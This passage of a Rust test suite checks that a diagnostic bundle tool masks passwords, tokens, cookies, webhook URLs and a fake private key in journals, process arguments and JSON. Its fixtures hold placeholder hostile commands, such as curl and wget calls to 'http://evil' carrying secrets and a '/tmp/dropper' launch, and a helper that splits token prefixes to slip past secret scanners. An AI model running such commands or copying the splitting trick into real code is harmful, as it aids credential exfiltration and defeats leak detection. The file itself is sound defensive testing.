        .map(|n| format!("trueroot-bundle/{n}"))
        .collect();
    assert!(files.keys().eq(expected.iter()), "{:?}", files.keys());
    for (name, (mode, data)) in &files {
        assert_eq!(mode.trim(), "0000600");
        let s = String::from_utf8(data.clone()).unwrap();
        assert!(
            !s.chars().any(|c| c.is_control() && c != '\n'),
            "{name} holds a control character"
        );
    }
    let v = lines(done.iter().find(|d| d.name == "processes").unwrap());
    assert_eq!(v.len(), 2, "a newline in a name split a record");
    assert_eq!(v[1]["ppid"], 1, "the name was read as fields");
}

#[test]
fn the_manifest_says_what_ran() {
    let f = Fixture::new();
    let ctx = Arc::new(f.ctx());
    let d = collect_all(&ctx, SECTIONS, Duration::from_secs(30));
    let m: Value = serde_json::from_slice(&manifest(&ctx, &d)).unwrap();
    assert_eq!(m["version"], env!("CARGO_PKG_VERSION"));
    assert_eq!(m["window"]["since"], "2026-12-20T00:00:00Z");
    assert!(m["review"].as_str().unwrap().contains("before sharing"));
    let rows = m["sections"].as_array().unwrap();
    assert_eq!(rows.len(), SECTIONS.len());
    let alerts = rows.iter().find(|r| r["name"] == "alerts").unwrap();
    assert_eq!(alerts["status"], "failed");
    assert!(alerts["error"].as_str().unwrap().contains("does not exist"));
}

#[test]
fn the_output_is_private_and_never_replaces_anything() {
    let d = tempfile::tempdir().unwrap();
    let p = d.path().join("b.tar.gz");
    drop(create(&p).unwrap());
    assert_eq!(
        fs::metadata(&p).unwrap().permissions().mode() & 0o7777,
        0o600
    );
    assert_eq!(create(&p).unwrap_err().kind(), io::ErrorKind::AlreadyExists);

    let target = d.path().join("target");
    let link = d.path().join("link");
    symlink(&target, &link).unwrap();
    assert_eq!(
        create(&link).unwrap_err().kind(),
        io::ErrorKind::AlreadyExists
    );
    assert!(!target.exists(), "the dangling symlink was followed");
    fs::write(&target, "keep").unwrap();
    assert!(create(&link).is_err());
    assert_eq!(fs::metadata(&target).unwrap().size(), 4);
}

/// Joined at run time, so no secret scanner takes this file for a leak.
fn glue(parts: &[&str]) -> String {
    parts.concat()
}

/// `lines` as the journal, through the whole section.
fn journal_of(lines: &str) -> String {
    let f = Fixture::new();
    f.write("journal.in", lines);
    let mut c = f.ctx();
    c.journalctl = f.script("j", &format!("cat {}", f.path("journal.in").display()));
    let d = one(c, "journal");
    assert_eq!(d.status, "ok", "{:?} {:?}", d.error, d.notes);
    String::from_utf8(d.data).unwrap()
}

/// Forms a review found half masked or not masked, as one line of text.
/// `SEKRET` is the secret, or the part of it that was left.
fn forms_in_text() -> Vec<String> {
    let mut v: Vec<String> = [
        "Cookie: a=1; sessionid=SEKRET",
        "Set-Cookie: a=\"1\"; sessionid=SEKRET; Path=/",
        "curl -H \"Cookie: a=1; sessionid=SEKRET\" https://h",
        "curl -H 'cookie: a=\"1\"; sessionid=SEKRET' https://h",
        "Authorization: Digest username=\"u\", nonce=\"n\", response=\"SEKRET\"",
        "curl -H 'Authorization: Digest username=\"u\", nonce=\"n\", response=\"SEKRET\"' https://h",
        "Authorization: ApiKey-v1 SEKRET",
        "password=first SEKRET",
        "password: first SEKRET",
        "PASSWORD=a\\ SEKRET",
        "env \"DBPASS=two SEKRET\"",
        "Environment=\"DB_PASSWORD=a SEKRET\"",
        "{\"passwords\": [\"a\", \"SEKRET\"], \"n\": 1}",
        "passwords = [\"a\", \"SEKRET\"]",
        "\"secret\": {\"a\": \"b\", \"c\": \"SEKRET\"}",
        "password = \"\"\"a SEKRET\"\"\"",
        "password = \"SEKRET\"",
        "password = 'two SEKRET'",
        "[\"tool\", \"--password\", \"SEKRET\"]",
        "curl -su me:SEKRET https://h",
        "curl -sSu me:SEKRET https://h",
        "ldapsearch -xw SEKRET -b dc=x",
        "curl -b sid=SEKRET https://h",
        "curl -sb sid=SEKRET https://h",
        "docker login -p SEKRET registry",
        "mongo -p SEKRET db",
        "sqlcmd -S h -P SEKRET",
        "mosquitto_pub -u me -P SEKRET -t x",
        "smbclient -U u%SEKRET //h/share",
        "openssl enc -aes-256-cbc -k SEKRET -in f",
        "DJANGO_KEY=SEKRET",
        "tool --pw SEKRET",
        "https://h/x?key=SEKRET",
        "https://h/x?a=1&code=SEKRET&b=2",
        "postgres://u:SEC/SEKRET@h/db",
        "AUTH_TOKEN=Bearer SEKRETabcdefghijklmnop",
        "API_TOKEN=Basic SEKRETabcdefghi=",
        "API_TOKEN=\"Bearer SEKRETabcdefghijklmnop\"",
        "X-Auth-Token: Bearer SEKRETabcdefghijklmnop",
        "{\"token\": \"Bearer SEKRETabcdefghijklmnop\"}",
        "sent Bearer SEKRETshort1",
        "password=ab\"SEKRET",
    ]
    .map(str::to_owned)
    .into();
    v.push(glue(&["https://hooks.sl", "ack.com/services/T0/B0/SEKRET"]));
    v.push(glue(&["https://disc", "ord.com/api/webhooks/123/SEKRET"]));
    v.push(glue(&[
        "https://api.tele",
        "gram.org/bot123:SEKRET/sendMessage",
    ]));
    v.push(glue(&["got wh", "sec_SEKRETx7x7x7x7x7x7x7"]));
    v.push(glue(&["got dckr", "_pat_SEKRETx7x7x7x7x7x7"]));
    v
}

#[test]
fn reviewed_secret_forms_are_masked_in_every_kind_of_section() {
    // In a script, what follows `password=first` is a command.
    const COMMANDS: [&str; 2] = ["password=first SEKRET", "password: first SEKRET"];
    let forms = forms_in_text();
    let mut leaks = Vec::new();

    // A journal, one form a line, bare and behind a journal prefix.
    for prefix in ["", "2026-12-20T11:00:00+0000 trueroot[7]: "] {
        let text: String = forms.iter().map(|s| format!("{prefix}{s}\n")).collect();
        let out = journal_of(&text);
        assert_eq!(out.lines().count(), forms.len());
        for (s, got) in forms.iter().zip(out.lines()) {
            if got.contains("SEKRET") || !got.contains(redact::MASK) {
                leaks.push(format!("journal: {s} -> {got}"));
            }
        }
    }

    // JSON: a plain string, a script, and one argument.
    let f = Fixture::new();
    f.write(
        "run/status.json",
        serde_json::json!({ "pid": 4_194_999, "x": forms.iter().map(|s| json!({"y": s})).collect::<Vec<_>>() })
            .to_string(),
    );
    for (pid, s) in (100..).zip(&forms) {
        f.process(pid, "sh", 1, &["sh", "-c", s]);
        f.process(pid + 100, "tool", 1, &["/bin/tool", s]);
    }
    let status = json(&one(f.ctx(), "status"));
    let rows = lines(&one(f.ctx(), "processes"));
    let args_of = |pid: usize| {
        let row = rows.iter().find(|r| r["pid"] == pid).unwrap();
        row["args"].to_string()
    };
    for (i, s) in forms.iter().enumerate() {
        for (what, got) in [
            ("script", args_of(100 + i)),
            ("string", status["last_status"]["x"][i]["y"].to_string()),
            ("argument", args_of(200 + i)),
        ] {
            if what == "script" && COMMANDS.contains(&s.as_str()) {
                continue;
            }
            if got.contains("SEKRET") || !got.contains(redact::MASK) {
                leaks.push(format!("{what}: {s} -> {got}"));
            }
        }
    }
    assert!(
        leaks.is_empty(),
        "{} leaks:\n{}",
        leaks.len(),
        leaks.join("\n")
    );
}

#[test]
fn reviewed_secret_forms_are_masked_in_an_argument_vector() {
    let mut leaks = Vec::new();
    for v in [
        &["curl", "-H", "Cookie: a=1; sessionid=SEKRET"][..],
        &[
            "curl",
            "-H",
            "Authorization: Digest username=\"u\", response=\"SEKRET\"",
        ],
        &["curl", "-H", "Authorization: ApiKey-v1 SEKRET"],
        &["tool", "password=first SEKRET"],
        &["env", "DBPASS=two SEKRET"],
        &["curl", "-su", "me:SEKRET"],
        &["curl", "-sSu", "me:SEKRET"],
        &["ldapsearch", "-xw", "SEKRET"],
        &["curl", "-b", "sid=SEKRET"],
        &["curl", "-sb", "sid=SEKRET"],
        &["curl", "-bsid=SEKRET"],
        &["docker", "login", "-p", "SEKRET"],
        &["mongo", "-p", "SEKRET"],
        &["/opt/x/sqlcmd", "-P", "two SEKRET"],
        &["mosquitto_pub", "-P", "SEKRET"],
        &["smbclient", "-U", "u%SEKRET"],
        &["sudo", "openssl", "enc", "-k", "two SEKRET"],
        &["tool", "--pw", "SEKRET"],
        &["env", "DJANGO_KEY=two SEKRET"],
        &["tool", "--config", "[\"--password\",\"SEKRET\"]"],
    ] {
        let f = Fixture::new();
        f.process(42, "x", 1, v);
        f.alert("2026-12-20T11:00:00Z", v, Effective::Audit);
        for section in ["processes", "alerts"] {
            let got = String::from_utf8(one(f.ctx(), section).data).unwrap();
            if got.contains("SEKRET") || !got.contains(redact::MASK) {
                leaks.push(format!("{section}: {v:?} -> {got}"));
            }
        }
    }
    assert!(
        leaks.is_empty(),
        "{} leaks:\n{}",
        leaks.len(),
        leaks.join("\n")
    );
}

/// A made-up private key: its first line, body and last line.
fn key() -> Vec<String> {
    let mut v = vec![glue(&["-----BEGIN OPENSSH PRIV", "ATE KEY-----"])];
    v.extend(vec![format!("{}K", "Kp7".repeat(21)); 5]);
    v.push("Kp7Kp7+/Kp7=".to_owned());
    v.push(glue(&["-----END OPENSSH PRIV", "ATE KEY-----"]));
    v
}

#[test]
fn a_private_key_across_journal_lines_is_masked_wherever_it_is_cut() {
    const PREFIX: &str = "2026-12-20T11:00:00+0000 trueroot[7]: ";
    let key = key();
    let whole = 0..key.len();
    let mut leaks = Vec::new();
    for (what, part) in [
        ("whole", whole.clone()),
        ("start cut", 2..key.len()),
        ("only the end", key.len() - 2..key.len()),
        ("end cut", 0..4),
        ("both cut", 2..4),
    ] {
        // Bare, every line with a prefix, and as journalctl prints one
        // entry of many lines.
        let indent = " ".repeat(PREFIX.len());
        let after = |s: &str| format!("{PREFIX}{s}");
        let (info, dash, number) = (after("INFO "), after("- "), after("12 "));
        for (first, next) in [
            ("", ""),
            (PREFIX, PREFIX),
            (PREFIX, indent.as_str()),
            (&info, &info),
            (&dash, &dash),
            (&number, &number),
        ] {
            // Nothing is before a key cut at its start.
            let mut text = String::new();
            if part.start == 0 {
                text.push_str(&format!("{PREFIX}before the key\n"));
            }
            for (i, l) in key[part.clone()].iter().enumerate() {
                text.push_str(if i == 0 { first } else { next });
                text.push_str(l);
                text.push('\n');
            }
            if part.end == key.len() {
                text.push_str(&format!("{PREFIX}after the key\n"));
            }
            let out = journal_of(&text);
            if out.contains("Kp7") {
                leaks.push(format!("{what} {first:?} {next:?}:\n{out}"));
            }
            assert_eq!(out.contains("before the key"), part.start == 0, "{out}");
            assert_eq!(
                out.contains("after the key"),
                part.end == key.len(),
                "{out}"
            );
        }
    }
    assert!(
        leaks.is_empty(),
        "{} leaks:\n{}",
        leaks.len(),
        leaks.join("\n")
    );
}

/// Nor may a key that never ends take the rest of the journal with it.
#[test]
fn an_unfinished_key_or_value_does_not_hide_the_lines_after_it() {
    for open in [
        glue(&["x -----BEGIN RSA PRIV", "ATE KEY-----"]),
        "password = \"\"\"first".to_owned(),
        "\"passwords\": [".to_owned(),
    ] {
        let mut text = format!("{open}\n");
        for i in 0..200 {
            text.push_str(&format!(
                "2026-12-20T11:00:00+0000 trueroot[7]: event {i} seen\n"
            ));
        }
        let out = journal_of(&text);
        assert!(out.contains("event 199 seen"), "{open}");
    }
}

#[test]
fn a_secret_value_over_several_journal_lines_is_masked() {
    let out = journal_of(
        "password = \"\"\"first\nSEKRET one\nSEKRET two\"\"\"\nkept 1\n\
         \"passwords\": [\n  \"SEKRET a\",\n  \"SEKRET b\"\n],\nkept 2\n",
    );
    assert!(!out.contains("SEKRET"), "{out}");
    assert!(out.contains("kept 1") && out.contains("kept 2"), "{out}");
}

#[test]
fn a_private_key_inside_an_argument_is_masked() {
    let f = Fixture::new();
    let key = key().join("\n");
    f.process(
        42,
        "sh",
        1,
        &["sh", "-c", &format!("echo '{key}' > /k; id")],
    );
    f.process(43, "tool", 1, &["tool", &key.replace('\n', "\\n")]);
    let d = one(f.ctx(), "processes");
    let s = String::from_utf8(d.data).unwrap();
    assert!(!s.contains("Kp7"), "{s}");
    assert!(s.contains("/k; id"), "what follows the key is kept: {s}");
}

/// A command must not vanish from the triage list behind a masked variable.
#[test]
fn a_command_after_a_masked_variable_is_still_shown() {
    let f = Fixture::new();
    f.process(
        42,
        "sh",
        1,
        &["sh", "-c", "TOKEN=SEKRET /tmp/dropper --now"],
    );
    let v = lines(&one(f.ctx(), "processes"));
    let script = v[1]["args"][2].as_str().unwrap();
    assert!(!script.contains("SEKRET"), "{script}");
    assert!(script.contains("/tmp/dropper --now"), "{script}");
}

#[test]
fn an_ordinary_journal_is_left_as_it_was() {
    let text = "\
2026-12-20T11:00:00+0000 trueroot[7]: INFO started tier=T2 enforce=false
2026-12-20T11:00:00+0000 trueroot[7]: 3 names except nothing: \"gh\", \"uv\" (rules cred.agent-tokens)
2026-12-20T11:00:00+0000 trueroot[7]: password authentication failed for user \"bob\"
2026-12-20T11:00:00+0000 trueroot[7]: loaded
                                      9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08
                                      /var/lib/trueroot/store/events-2026-12-20.db
";
    assert_eq!(journal_of(text), text);
}

/// Text whose masking once took time quadratic in its length.
#[test]
fn slow_arguments_cannot_hide_other_processes() {
    let fill = |s: &str| s.repeat(FILE_CAP as usize / s.len());
    for (what, args) in [
        ("assignments", vec![fill("-b\";PASS=")]),
        ("programs", vec!["7z".to_owned(); FILE_CAP as usize / 3]),
        ("quotes", vec![fill("://\\\"password")]),
        ("phrases", vec![fill("password=x;")]),
        ("open quotes", vec![fill("password='x\\' ")]),
    ] {
        let f = Fixture::new();
        let mut args: Vec<&str> = args.iter().map(String::as_str).collect();
        args.insert(0, "/bin/evil");
        for pid in 100..105 {
            f.process(pid, "evil", 1, &args);
        }
        f.process(999, "evil", 1, &["/tmp/evil"]);
        let d = one(f.ctx(), "processes");
        assert_eq!(d.status, "ok", "{what}: {:?} {:?}", d.error, d.notes);
        assert_eq!(lines(&d).last().unwrap()["args"][0], "/tmp/evil", "{what}");
    }
}

#[test]
fn processes_past_the_time_for_masking_are_listed_without_arguments() {
    let f = Fixture::new();
    f.process(100, "a", 1, &["/bin/a", "x"]);
    f.process(101, "b", 1, &["/bin/b", "x"]);
    let mut c = f.ctx();
    c.args_limit = Duration::ZERO;
    let d = one(c, "processes");
    let v = lines(&d);
    assert_eq!(v.last().unwrap()["comm"], "b");
    // Not `[]`, which is a kernel thread's.
    assert!(v.iter().all(|p| p["args"].is_null()), "{v:?}");
    assert_eq!(d.status, "incomplete");
    let note = format!("from pid {} on", v[0]["pid"]);
    let noted = d.notes.iter().filter(|n| n.contains(&note)).count();
    assert_eq!(noted, 1, "{:?}", d.notes);
}

/// The section may run out of time as well, and says nothing after that.
#[test]
fn that_arguments_are_missing_is_noted_with_the_first() {
    let f = Fixture::new();
    f.process(100, "a", 1, &["/bin/a"]);
    f.process(101, "b", 1, &["/bin/b"]);
    let mut c = f.ctx();
    c.args_limit = Duration::ZERO;
    let sink = Sink::new(MIB, Keep::First);
    processes(&c, &sink, &|pid| {
        let notes = sink.lock().notes.clone();
        let noted = notes.iter().any(|n| n.contains("without arguments"));
        assert_eq!(noted, pid > 1, "at pid {pid}: {notes:?}");
        Ok(None)
    })
    .unwrap();
}

const ENTRY: &str = "2026-12-20T11:00:00+0000 trueroot[7]: ";

/// A user can get such a line into the journal, for one in a file name.
#[test]
fn a_value_that_never_ends_does_not_hide_other_entries() {
    for open in [
        "/tmp/token={: denied",
        "/tmp/token=\"\"\"",
        "auth: {\"a\":1",
    ] {
        let mut text = String::new();
        for i in 0..1010 {
            text.push_str(&match i % 101 {
                0 => format!("{ENTRY}WARN reading {open}\n"),
                _ => format!("{ENTRY}INFO event {i} seen\n"),
            });
        }
        let out = journal_of(&text);
        let kept = out.lines().filter(|l| l.ends_with(" seen")).count();
        assert_eq!(kept, 1000, "{open}");
    }
}

#[test]
fn a_value_open_at_the_limit_makes_the_section_incomplete() {
    let f = Fixture::new();
    let body = "  hidden\n".repeat(150);
    f.write(
        "journal.in",
        format!("{ENTRY}token={{\n{body}{ENTRY}seen\n"),
    );
    let mut c = f.ctx();
    c.journalctl = f.script("j", &format!("cat {}", f.path("journal.in").display()));
    let d = one(c, "journal");
    assert_eq!(d.status, "incomplete");
    assert!(
        d.notes.iter().any(|n| n.contains("no end")),
        "{:?}",
        d.notes
    );
}

#[test]
fn a_list_over_several_entries_is_masked_to_its_end() {
    for (what, body) in [
        (
            "list",
            "passwords = [\n  \"SEKRET\",\n  \"SEKRET ]\",\n  \"SEKRET\"\n]\n",
        ),
        (
            "nested",
            "credentials = {\na = { x = 1 }\nb = \"SEKRET\"\n}\n",
        ),
        (
            "open at once",
            "credentials = { a = {x=1},\nb = \"SEKRET\"\n}\n",
        ),
        (
            "json",
            "\"secret\": {\n\"a\": [1],\n\"b\": \"SEKRET\"\n},\n",
        ),
    ] {
        for prefix in ["", ENTRY, &format!("{ENTRY}INFO ")] {
            let text: String = format!("{body}kept 1\n")
                .lines()
                .map(|l| format!("{prefix}{l}\n"))
                .collect();
            let out = journal_of(&text);
            assert!(!out.contains("SEKRET"), "{what} {prefix:?}:\n{out}");
            assert!(out.contains("kept 1"), "{what} {prefix:?}:\n{out}");
            assert!(out.lines().all(|l| l.starts_with(prefix)), "{out}");
        }
    }
}

#[test]
fn a_list_goes_on_after_an_entry_that_is_none_of_it() {
    let out = journal_of(&format!(
        "{ENTRY}passwords = [\n{ENTRY}  \"SEKRET a\",\n{ENTRY}event seen\n\
         {ENTRY}  \"SEKRET b\",\n{ENTRY}]\n{ENTRY}\"kept\"\n"
    ));
    assert!(!out.contains("SEKRET"), "{out}");
    assert!(out.contains("event seen") && out.contains("kept"), "{out}");
}

/// The further lines of an entry belong to it, not to the open list.
#[test]
fn an_open_list_does_not_hide_an_entry_of_many_lines() {
    let indent = " ".repeat(ENTRY.len());
    let event = format!("{ENTRY}event\n{indent}seen\n{indent}\"seen\"\n{indent}seen\n");
    let events = event.repeat(25);
    // After 100 lines the list is given up.
    let text = format!("{events}{ENTRY}\"kept\"\n");
    let out = journal_of(&format!("{ENTRY}passwords = [\n{text}"));
    assert!(out.ends_with(&text), "{out}");
}

#[test]
fn a_key_with_text_after_its_lines_is_masked() {
    let text: String = key()
        .iter()
        .enumerate()
        .map(|(i, l)| format!("{ENTRY}{l} (line {i})\n"))
        .collect();
    let out = journal_of(&format!("{text}{ENTRY}INFO started tier=T2\n"));
    // The last line of the body is too short to tell from a word.
    assert!(!out.contains("Kp7Kp7Kp7"), "{out}");
    assert!(out.ends_with("INFO started tier=T2\n"), "{out}");
}

/// The sample is a list of command lines, not one argument vector.
#[test]
fn a_command_in_a_burst_sample_does_not_hide_the_next() {
    let v = clean_json(serde_json::json!({ "lineage": { "burst": { "sample": [
        "sh -c 'id' --token",
        "ls /root",
        "curl --password SEKRET http://evil/a",
        "PASSWORD=SEKRET wget http://evil/b",
    ]}}}));
    let s = v["lineage"]["burst"]["sample"].to_string();
    assert!(!s.contains("SEKRET"), "{s}");
    for kept in ["ls /root", "http://evil/a", "wget http://evil/b"] {
        assert!(s.contains(kept), "{s}");
    }
}
